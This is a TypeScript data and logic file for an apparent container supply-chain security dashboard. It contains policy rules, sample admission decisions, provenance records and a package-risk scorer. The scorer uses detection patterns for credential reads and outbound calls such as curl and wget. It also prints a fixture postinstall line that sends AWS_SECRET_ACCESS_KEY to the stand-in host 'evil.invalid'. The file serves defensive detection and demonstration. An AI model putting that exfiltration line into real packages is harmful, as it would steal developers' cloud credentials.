export interface RuleEval {
  name: string;
  status: 'pass' | 'fail' | 'waived';
  reason?: string;
  remediation?: string;
  latencyMs: number;
}

export interface Decision {
  id: string;
  image: string;
  digest: string;
  namespace: string;
  mode: 'enforce' | 'audit';
  verdict: 'allow' | 'deny';
  trustScore: number;
  timestamp: string;
  failedRule?: string;
  reason?: string;
  remediation?: string;
  rulesEvaluated?: RuleEval[];
}

export interface ProvenanceNodeData {
  id: string;
  title: string;
  subtitle: string;
  type: string;
  status: 'verified' | 'warning' | 'unverified';
  details: Record<string, string>;
  rawJson?: string;
}

export interface ToastNotification {
  id: string;
  type: 'success' | 'warning' | 'error' | 'info';
  message: string;
}

export interface LedgerBlock {
  index: number;
  decisionId: string;
  timestamp: string;
  verdict: 'allow' | 'deny';
  mode: string;
  image: string;
  prevHash: string;
  hash: string;
  tampered?: boolean;
}

export interface RiskFactorItem {
  category: 'known_malicious' | 'typosquatting' | 'confusion' | 'static_analysis';
  name: string;
  score: number;
  severity: string;
  evidence: string;
}

export interface PackageRiskResult {
  name: string;
  ecosystem: string;
  score: number;
  riskLevel: 'LOW' | 'MEDIUM' | 'HIGH' | 'CRITICAL';
  isMalicious: boolean;
  hardGateTriggered?: boolean;
  source?: 'python-service' | 'go-fallback' | 'local-fixture';
  factors: RiskFactorItem[];
  astSnippet: string;
}

export interface PolicyRuleInfo {
  id: string;
  severity: string;
  enforcement: string;
  description: string;
}

export interface PolicyExemption {
  id: string;
  cve?: string;
  owner: string;
  reason: string;
  expires_at: string;
  scope?: { namespace?: string; image?: string };
}

export type SimPreset =
  | 'clean'
  | 'unsigned'
  | 'missing-vuln'
  | 'vex-affected'
  | 'tampered-layer'
  | 'typosquat'
  | 'stale-build'
  | 'rollback'
  | 'cve-vex';

export const EMPIRICAL_BENCHMARKS = {
  kindColdP50Ms: 74.22,
  kindColdP95Ms: 106.18,
  kindWarmP50Ms: 16.80,
  kindWarmP95Ms: 84.98,
  inProcessWarmP95Ms: 7.03,
  inProcessThroughputRps: 3323,
  attackLabEngine: '14 / 14',
  attackLabLive: '22 / 22 (02-23)',
  osvSnapshotEntries: 200,
  osvLookupRecall: '60 / 60 (100%)',
  heuristicIndependentRecall: '0 / 60 (0.0%)',
  heuristicCleanFpr: '0 / 40 (0.0%)',
};

export const POLICY_RULES_DEFAULT: PolicyRuleInfo[] = [
  { id: 'signature_required', severity: 'CRITICAL', enforcement: 'FAIL_CLOSED', description: 'Valid ECDSA signature or Fulcio keyless OIDC identity matching namespace TrustPolicy' },
  { id: 'provenance_required', severity: 'CRITICAL', enforcement: 'FAIL_CLOSED', description: 'SLSA Build L3 provenance builder, source repository, and digest subject verification' },
  { id: 'sbom_required', severity: 'HIGH', enforcement: 'FAIL_CLOSED', description: 'Present, parseable CycloneDX/SPDX SBOM with >= 1 component and PURL ecosystems' },
  { id: 'vulnerability_gate', severity: 'CRITICAL', enforcement: 'FAIL_CLOSED', description: 'Requires parseable vuln scan (vuln_scan_missing/unparseable deny) and signed not_affected/fixed OpenVEX' },
  { id: 'base_image_allowlist', severity: 'HIGH', enforcement: 'FAIL_CLOSED', description: 'Base digest derived from SLSA resolvedDependencies first, verified against allowlist' },
  { id: 'dependency_risk_gate', severity: 'HIGH', enforcement: 'FAIL_CLOSED', description: 'Dependency risk score <= namespace TrustPolicy threshold and zero malicious packages' },
  { id: 'build_too_old', severity: 'MEDIUM', enforcement: 'FAIL_CLOSED', description: 'Build timestamp derived from SLSA provenance first; build age <= max_age_hours' },
  { id: 'rollback_detected', severity: 'MEDIUM', enforcement: 'FAIL_CLOSED', description: 'Anti-rollback gate blocking builds older than persisted admitted timestamps' },
  { id: 'privileged_workload_extra_scrutiny', severity: 'CRITICAL', enforcement: 'FAIL_CLOSED', description: 'Rejects privileged, hostNetwork, or hostPath workloads lacking security exception' },
];

export const INITIAL_DECISIONS: Decision[] = [
  {
    id: 'DEC-2026-9011',
    image: 'localhost:5001/sample-app@sha256:957116efdcf8e4a3527d7bfed45cf81504f838ddb2787f79dcc37c444dec406f',
    digest: 'sha256:957116efdcf8e4a3527d7bfed45cf81504f838ddb2787f79dcc37c444dec406f',
    namespace: 'prod',
    mode: 'enforce',
    verdict: 'allow',
    trustScore: 100,
    timestamp: '2 mins ago',
    rulesEvaluated: [
      { name: 'signature_required', status: 'pass', latencyMs: 0.12 },
      { name: 'provenance_required', status: 'pass', latencyMs: 0.18 },
      { name: 'sbom_required', status: 'pass', latencyMs: 0.08 },
      { name: 'vulnerability_gate', status: 'pass', latencyMs: 0.15 },
      { name: 'base_image_allowlist', status: 'pass', latencyMs: 0.06 },
      { name: 'dependency_risk_gate', status: 'pass', latencyMs: 0.11 },
      { name: 'build_too_old', status: 'pass', latencyMs: 0.05 },
      { name: 'rollback_detected', status: 'pass', latencyMs: 0.04 },
      { name: 'privileged_workload_extra_scrutiny', status: 'pass', latencyMs: 0.04 },
    ],
  },
  {
    id: 'DEC-2026-9010',
    image: 'localhost:5001/unsigned-app:v1.0.0',
    digest: 'sha256:a3d8aaa63ed8a129035bf409c90b6a1e3895e7d5d713c4918e69e09d17d0961d',
    namespace: 'prod',
    mode: 'enforce',
    verdict: 'deny',
    trustScore: 0,
    timestamp: '6 mins ago',
    failedRule: 'signature_required',
    reason: 'Artifact has zero valid cryptographic signatures matching namespace prod TrustPolicy',
    remediation: 'Sign the image digest with Cosign key or pinned workflow in TrustPolicy allowedIdentities',
    rulesEvaluated: [
      { name: 'signature_required', status: 'fail', latencyMs: 0.10 },
      { name: 'provenance_required', status: 'fail', latencyMs: 0.08 },
      { name: 'sbom_required', status: 'fail', latencyMs: 0.07 },
      { name: 'vuln_scan_missing', status: 'fail', latencyMs: 0.09 },
    ],
  },
  {
    id: 'DEC-2026-9009',
    image: '127.0.0.1:5001/scenario-20-missing-vuln-scan:v1.0.0',
    digest: 'sha256:7c12895b777b311a2f64d2e8b8c459012a45b812f8e12349012a450129bc7891',
    namespace: 'prod',
    mode: 'enforce',
    verdict: 'deny',
    trustScore: 80,
    timestamp: '14 mins ago',
    failedRule: 'vuln_scan_missing',
    reason: 'Vulnerability scan attestation is missing; unscanned artifacts cannot be assumed clean',
    remediation: 'Run Trivy or Grype and attach a DSSE-signed vulnerability scan attestation',
    rulesEvaluated: [
      { name: 'signature_required', status: 'pass', latencyMs: 0.11 },
      { name: 'provenance_required', status: 'pass', latencyMs: 0.14 },
      { name: 'sbom_required', status: 'pass', latencyMs: 0.09 },
      { name: 'vuln_scan_missing', status: 'fail', latencyMs: 0.12 },
    ],
  },
  {
    id: 'DEC-2026-9008',
    image: 'localhost:5001/sample-app:v0.9.0',
    digest: 'sha256:9dd2625a1ff2859b8d8b01d8f7822c0f528942fe56cfe7a1e7c38d3b8d72d679',
    namespace: 'staging',
    mode: 'audit',
    verdict: 'allow',
    trustScore: 80,
    timestamp: '35 mins ago',
    failedRule: 'build_too_old',
    reason: 'Image build age exceeds 720-hour TrustPolicy limit (non-blocking in audit namespace)',
    remediation: 'Rebuild container image from latest source to refresh pipeline freshness',
    rulesEvaluated: [
      { name: 'signature_required', status: 'pass', latencyMs: 0.10 },
      { name: 'provenance_required', status: 'pass', latencyMs: 0.12 },
      { name: 'build_too_old', status: 'fail', latencyMs: 0.06 },
    ],
  },
];

export const PROVENANCE_FLOW: ProvenanceNodeData[] = [
  {
    id: 'commit',
    title: 'Git Commit',
    subtitle: '12773ca (HEAD)',
    type: 'Source Repo',
    status: 'verified',
    details: {
      Repository: 'https://github.com/BYTEGUARDIAN14/AEGISCHAIN',
      Branch: 'refs/heads/main',
      'Commit SHA': '12773cab7e3f63bee0290ce826134bb611f0fa33',
      'Secret Scan': 'gitleaks 0 findings (42 commits)',
    },
    rawJson: `{
  "commit": "12773cab7e3f63bee0290ce826134bb611f0fa33",
  "branch": "refs/heads/main",
  "gitleaks_findings": 0,
  "repository": "https://github.com/BYTEGUARDIAN14/AEGISCHAIN"
}`,
  },
  {
    id: 'workflow',
    title: 'CI Workflow Identity',
    subtitle: 'reusable-secure-pipeline.yml',
    type: 'GitHub OIDC',
    status: 'verified',
    details: {
      Workflow: '.github/workflows/reusable-secure-pipeline.yml@refs/heads/main',
      'OIDC Issuer': 'https://token.actions.githubusercontent.com',
      Enforcement: 'Namespace TrustPolicy allowedIdentities',
      'Persisted Credentials': 'false (harden-runner audit/block)',
    },
    rawJson: `{
  "issuer": "https://token.actions.githubusercontent.com",
  "identity": "https://github.com/BYTEGUARDIAN14/AEGISCHAIN/.github/workflows/reusable-secure-pipeline.yml@refs/heads/main",
  "policy_source": "TrustPolicy/prod-strict-policy"
}`,
  },
  {
    id: 'builder',
    title: 'SLSA L3 Provenance',
    subtitle: 'generator_container_slsa3',
    type: 'Isolated Builder',
    status: 'verified',
    details: {
      'Builder ID': 'generator_container_slsa3.yml@refs/tags/v2.0.0',
      'Base Digest': 'sha256:e2e927ec666b... (Distroless nonroot)',
      'Timestamp Source': 'SLSA finishedOn (overrides OCI labels)',
    },
    rawJson: `{
  "_type": "https://in-toto.io/Statement/v1",
  "predicateType": "https://slsa.dev/provenance/v1",
  "predicate": {
    "buildDefinition": {
      "resolvedDependencies": [
        { "uri": "gcr.io/distroless/static:nonroot", "digest": { "sha256": "e2e927ec666b..." } }
      ]
    },
    "runDetails": {
      "builder": { "id": "https://github.com/slsa-framework/slsa-github-generator/.github/workflows/generator_container_slsa3.yml@refs/tags/v2.0.0" }
    }
  }
}`,
  },
  {
    id: 'sbom',
    title: 'CycloneDX SBOM',
    subtitle: 'PURL Ecosystem Map',
    type: 'SBOM Attestation',
    status: 'verified',
    details: {
      Format: 'CycloneDX 1.6 JSON (Syft 1.16.0)',
      'Ecosystems': 'pkg:golang/*, pkg:deb/* parsed from PURL',
      'Empty Gate': 'sbom_empty / sbom_unparseable reject 0-component BOMs',
    },
    rawJson: `{
  "predicateType": "https://cyclonedx.org/schema",
  "bomFormat": "CycloneDX",
  "specVersion": "1.6",
  "components": [
    { "name": "stdlib", "purl": "pkg:golang/stdlib@1.23.2", "ecosystem": "go" },
    { "name": "base-files", "purl": "pkg:deb/debian/base-files@13.8", "ecosystem": "deb" }
  ]
}`,
  },
  {
    id: 'vex',
    title: 'Vuln Scan + OpenVEX',
    subtitle: 'Fail-Closed Gate',
    type: 'VEX / CVE Gate',
    status: 'verified',
    details: {
      'Scan Requirement': 'vuln_scan_missing & vuln_scan_unparseable deny unscanned images',
      'VEX Signature': 'Requires DSSE cryptographic check (signed == true)',
      'Accepted Status': 'not_affected or fixed only (affected rejects)',
    },
    rawJson: `{
  "vulnerability_scan": { "present": true, "unparseable": false },
  "vex_statements": [
    { "cve": "CVE-2023-38606", "status": "not_affected", "signed": true }
  ]
}`,
  },
  {
    id: 'digest',
    title: 'Signed OCI Digest',
    subtitle: 'sha256:957116ef...',
    type: 'Container Image',
    status: 'verified',
    details: {
      Reference: 'localhost:5001/sample-app:v1.0.0',
      Digest: 'sha256:957116efdcf8e4a3527d7bfed45cf81504f838ddb2787f79dcc37c444dec406f',
      CacheKey: 'namespace:repo:digest:policy:keyFingerprint',
      Mutation: 'Rewritten to immutable @sha256 by /mutate webhook',
    },
    rawJson: `{
  "image": "localhost:5001/sample-app@sha256:957116efdcf8e4a3527d7bfed45cf81504f838ddb2787f79dcc37c444dec406f",
  "dsse_verified": true,
  "trust_score": 100
}`,
  },
  {
    id: 'pod',
    title: 'Kind Cluster Pod',
    subtitle: '1/1 Running (prod)',
    type: 'K8s Admission',
    status: 'verified',
    details: {
      Cluster: 'kind-aegischain-cluster (cert-manager v1.16.2)',
      Namespace: 'prod (mode: enforce)',
      Webhooks: 'mutate.aegischain.dev -> validate.aegischain.dev',
      State: 'Persisted across restarts via /app/state/admission-state.json',
    },
    rawJson: `{
  "kind": "Pod",
  "metadata": {
    "name": "signed-sample-app",
    "namespace": "prod",
    "annotations": { "aegischain.dev/verified-by": "AegisChain Trust Engine v1.0.0" }
  },
  "spec": {
    "containers": [{ "name": "app", "image": "localhost:5001/sample-app@sha256:957116ef..." }]
  }
}`,
  },
];

export const INITIAL_LEDGER_BLOCKS: LedgerBlock[] = [
  {
    index: 0,
    decisionId: 'DEC-GENESIS-0000',
    timestamp: '2026-12-13T06:00:00Z',
    verdict: 'allow',
    mode: 'genesis',
    image: 'system/genesis-anchor',
    prevHash: '0000000000000000000000000000000000000000000000000000000000000000',
    hash: '',
  },
  {
    index: 1,
    decisionId: 'DEC-2026-9008',
    timestamp: '2026-12-13T06:15:10Z',
    verdict: 'allow',
    mode: 'audit',
    image: 'localhost:5001/sample-app:v0.9.0',
    prevHash: '',
    hash: '',
  },
  {
    index: 2,
    decisionId: 'DEC-2026-9009',
    timestamp: '2026-12-13T06:28:42Z',
    verdict: 'deny',
    mode: 'enforce',
    image: '127.0.0.1:5001/scenario-20-missing-vuln-scan:v1.0.0',
    prevHash: '',
    hash: '',
  },
  {
    index: 3,
    decisionId: 'DEC-2026-9010',
    timestamp: '2026-12-13T06:55:29Z',
    verdict: 'deny',
    mode: 'enforce',
    image: 'localhost:5001/unsigned-app:v1.0.0',
    prevHash: '',
    hash: '',
  },
  {
    index: 4,
    decisionId: 'DEC-2026-9011',
    timestamp: '2026-12-13T06:55:35Z',
    verdict: 'allow',
    mode: 'enforce',
    image: 'localhost:5001/sample-app@sha256:957116ef...',
    prevHash: '',
    hash: '',
  },
];

export function buildOpaInputForPreset(preset: SimPreset, namespace: 'prod' | 'staging'): Record<string, unknown> {
  const nowIso = new Date(Date.now() - 10 * 60 * 1000).toISOString();
  const staleIso = new Date(Date.now() - 45 * 24 * 3600 * 1000).toISOString();
  const baseDigest = 'sha256:1111111111111111111111111111111111111111111111111111111111111111';

  const cleanInput: Record<string, unknown> = {
    mode: namespace === 'staging' ? 'audit' : 'enforce',
    policy: {
      allowed_issuers: ['https://token.actions.githubusercontent.com'],
      allowed_identities: [
        '^https://github\\.com/BYTEGUARDIAN14/AEGISCHAIN/\\.github/workflows/(reusable-secure-pipeline|sample-app-release)\\.yml@refs/heads/main$',
      ],
      trusted_builders: [
        'https://github.com/slsa-framework/slsa-github-generator/.github/workflows/generator_container_slsa3.yml@refs/tags/v2.0.0',
      ],
      expected_source_repo: 'https://github.com/BYTEGUARDIAN14/aegischain',
    },
    subject: {
      image: 'localhost:5001/sample-app:v1.0.0',
      digest: baseDigest,
    },
    signature: {
      valid: true,
      mode: 'keyless',
      issuer: 'https://token.actions.githubusercontent.com',
      identity: 'https://github.com/BYTEGUARDIAN14/AEGISCHAIN/.github/workflows/reusable-secure-pipeline.yml@refs/heads/main',
    },
    provenance: {
      present: true,
      unparseable: false,
      builder_id: 'https://github.com/slsa-framework/slsa-github-generator/.github/workflows/generator_container_slsa3.yml@refs/tags/v2.0.0',
      source_repo: 'https://github.com/BYTEGUARDIAN14/aegischain',
      subject_digest: baseDigest,
    },
    sbom: { present: true, unparseable: false, component_count: 8 },
    vulnerability_scan: { present: true, unparseable: false, vex_unparseable: false },
    vulnerabilities: [],
    vex_statements: [],
    base_image: { digest: 'sha256:e2e927ec666bae08560abb3c55d0659eceabb657f56b6782ab500a9fc7f555e3' },
    risk: { score: 0, threshold: 65, has_malicious_packages: false },
    freshness: { built_at: nowIso, max_age_hours: 720, rollback: false },
    workload: { privileged: false, host_network: false, host_path: false },
  };

  switch (preset) {
    case 'unsigned':
      return { ...cleanInput, signature: { valid: false, mode: 'unknown', issuer: '', identity: '' } };
    case 'missing-vuln':
      return { ...cleanInput, vulnerability_scan: { present: false, unparseable: false, vex_unparseable: false } };
    case 'vex-affected':
      return {
        ...cleanInput,
        vulnerabilities: [{ id: 'CVE-2023-38606', severity: 'CRITICAL', kev: true }],
        vex_statements: [{ cve: 'CVE-2023-38606', status: 'affected', signed: true }],
      };
    case 'tampered-layer':
      return {
        ...cleanInput,
        provenance: { ...(cleanInput.provenance as object), subject_digest: 'sha256:differentdigest0000' },
      };
    case 'typosquat':
      return { ...cleanInput, risk: { score: 100, threshold: 65, has_malicious_packages: true } };
    case 'stale-build':
      return { ...cleanInput, freshness: { built_at: staleIso, max_age_hours: 720, rollback: false } };
    case 'rollback':
      return { ...cleanInput, freshness: { built_at: nowIso, max_age_hours: 720, rollback: true } };
    case 'cve-vex':
      return {
        ...cleanInput,
        vulnerabilities: [{ id: 'CVE-2023-44487', severity: 'CRITICAL', kev: true }],
        vex_statements: [{ cve: 'CVE-2023-44487', status: 'not_affected', signed: true }],
      };
    default:
      return cleanInput;
  }
}

export function calculatePackageRisk(name: string, ecosystem = 'npm', scriptText = ''): PackageRiskResult {
  const lower = name.toLowerCase().trim();
  const factors: RiskFactorItem[] = [];
  let isMalicious = false;
  let hardGate = false;
  let eco = ecosystem;

  if (lower === 'crossenv') {
    eco = 'npm';
    isMalicious = true;
    hardGate = true;
    factors.push(
      {
        category: 'known_malicious',
        name: 'osv_malicious_advisory',
        score: 100,
        severity: 'CRITICAL',
        evidence: 'Bundled advisory match MAL-2017-001 (steals env vars via postinstall)',
      },
      {
        category: 'typosquatting',
        name: 'separator_trick',
        score: 80,
        severity: 'CRITICAL',
        evidence: "Normalized match against popular package 'cross-env'",
      }
    );
  } else if (lower === 'requsts' || lower === 'reqests' || lower === 'lod-ash') {
    eco = lower === 'lod-ash' ? 'npm' : 'pypi';
    hardGate = true;
    factors.push({
      category: 'typosquatting',
      name: lower === 'lod-ash' ? 'separator_trick' : 'damerau_levenshtein_distance_1',
      score: 85,
      severity: 'CRITICAL',
      evidence: `Edit distance 1 / delimiter match against top package '${lower === 'lod-ash' ? 'lodash' : 'requests'}'`,
    });
  } else if (lower.startsWith('byteaegis-') || lower.includes('-internal') || lower.includes('corp-')) {
    hardGate = true;
    factors.push(
      {
        category: 'confusion',
        name: 'internal_naming_pattern',
        score: 50,
        severity: 'HIGH',
        evidence: 'Matches internal namespace prefix rule (dependency confusion vector)',
      },
      {
        category: 'confusion',
        name: 'inflated_version_number',
        score: 40,
        severity: 'HIGH',
        evidence: 'Version pattern matches high-version public shadowing heuristic',
      }
    );
  }

  if (scriptText.trim()) {
    if (/aws_secret|github_token|process\.env|os\.environ/i.test(scriptText)) {
      isMalicious = true;
      hardGate = true;
      factors.push({
        category: 'static_analysis',
        name: 'credential_exfiltration_pattern',
        score: 90,
        severity: 'CRITICAL',
        evidence: 'Install script reads sensitive environment credentials',
      });
    }
    if (/curl\s+|wget\s+|http\.request|requests\.get|urllib|socket/i.test(scriptText)) {
      hardGate = true;
      factors.push({
        category: 'static_analysis',
        name: 'outbound_network_call',
        score: 55,
        severity: 'HIGH',
        evidence: 'Install lifecycle script performs outbound network I/O',
      });
    }
  }

  const rawScore = factors.reduce((acc, f) => acc + f.score, 0);
  let score = Math.min(100, rawScore);
  if (hardGate) score = Math.max(score, 85);
  if (isMalicious) score = 100;

  const riskLevel: PackageRiskResult['riskLevel'] =
    score >= 80 ? 'CRITICAL' : score >= 50 ? 'HIGH' : score >= 25 ? 'MEDIUM' : 'LOW';

  const astSnippet =
    scriptText.trim() ||
    (lower === 'crossenv'
      ? `// Fixture: MAL-2017-001 postinstall exfiltration pattern
"scripts": { "postinstall": "node setup.js" }
const env = process.env;
require('https').request({ host: 'evil.invalid', path: '/?t=' + env.AWS_SECRET_ACCESS_KEY });`
      : `// No install-time script supplied; offline fixture checks name-based heuristics only.`);

  return {
    name: name || 'unknown',
    ecosystem: eco,
    score,
    riskLevel,
    isMalicious,
    hardGateTriggered: hardGate,
    source: 'local-fixture',
    factors,
    astSnippet,
  };
}
